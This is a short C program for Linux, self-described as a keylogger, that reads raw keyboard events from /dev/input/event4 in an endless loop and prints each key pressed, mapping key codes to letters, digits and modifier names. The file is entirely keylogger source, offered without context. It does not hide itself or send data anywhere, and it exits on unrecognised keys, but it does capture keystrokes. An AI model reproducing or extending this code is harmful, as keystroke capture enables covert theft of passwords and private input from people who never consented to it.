#include <stdio.h>
#include <stdlib.h>
#include <fcntl.h>
#include <unistd.h>
#include <linux/input.h>

char* charFrom(int code){
    switch(code){
        case 14:
            return "<BACK>";
        case 15:
            return "<TAB>";
        case 16:
            return "Q";
        case 17:
            return "W";
        case 18:
            return "E";
        case 19:
            return "R";
        case 20:
            return "T";
        case 21:
            return "Y";
        case 22:
            return "U";
        case 23:
            return "I";
        case 24:
            return "O";
        case 25:
            return "P";
        case 26:
            return "[";
        case 27:
            return "]";
        case 28:
            return "<ENTER>";
        case 29:
            return "<LCTRL>";
        case 30:
            return "A";
        case 31:
            return "S";
        case 32:
            return "D";
        case 33:
            return "F";
        case 34:
            return "G";
        case 35:
            return "H";
        case 36:
            return "J";
        case 37:
            return "K";
        case 38:
            return "L";
        case 39:
            return ";";
        case 40:
            return "'";
        case 41:
            return "`";
        case 42:
            return "<LSHIFT>";
        case 43:
            return "\\";
        case 44:
            return "Z";
        case 45:
            return "X";
        case 46:
            return "C";
        case 47:
            return "V";
        case 48:
            return "B";
        case 49:
            return "N";
        case 50:
            return "M";
        case 51:
            return ",";
        case 52:
            return ".";
        case 53:
            return "/";
        case 54:
            return "<RSHIFT>";
        case 55:
            return "*";
        case 56:
            return "<LALT>";
        case 57:
            return " ";
        case 58:
            return "<CAPS>";
        default:
            printf("Unidentified\n");
            exit(-1);
    }
}

int main(){
    char* path = "/dev/input/event4";

    struct input_event ie;

    printf("Keylogger is running...\n");

    int fd = open(path, O_RDONLY);
    if(fd == -1){
        fprintf(stderr, "Could not open the file\n");
        exit(-1);
    }

    while(1){
        read(fd, &ie, sizeof(ie));
        if(ie.type != EV_KEY || ie.value == 0){
            continue;
        }

        if(ie.code >= 2 && ie.code <= 11){
            // for numerical inputs
            printf("Key Pressed : %d\n", ((ie.code - 1) % 10));
        }else{
            printf("Key Pressed: %s\n", charFrom(ie.code));
        }
    }
}
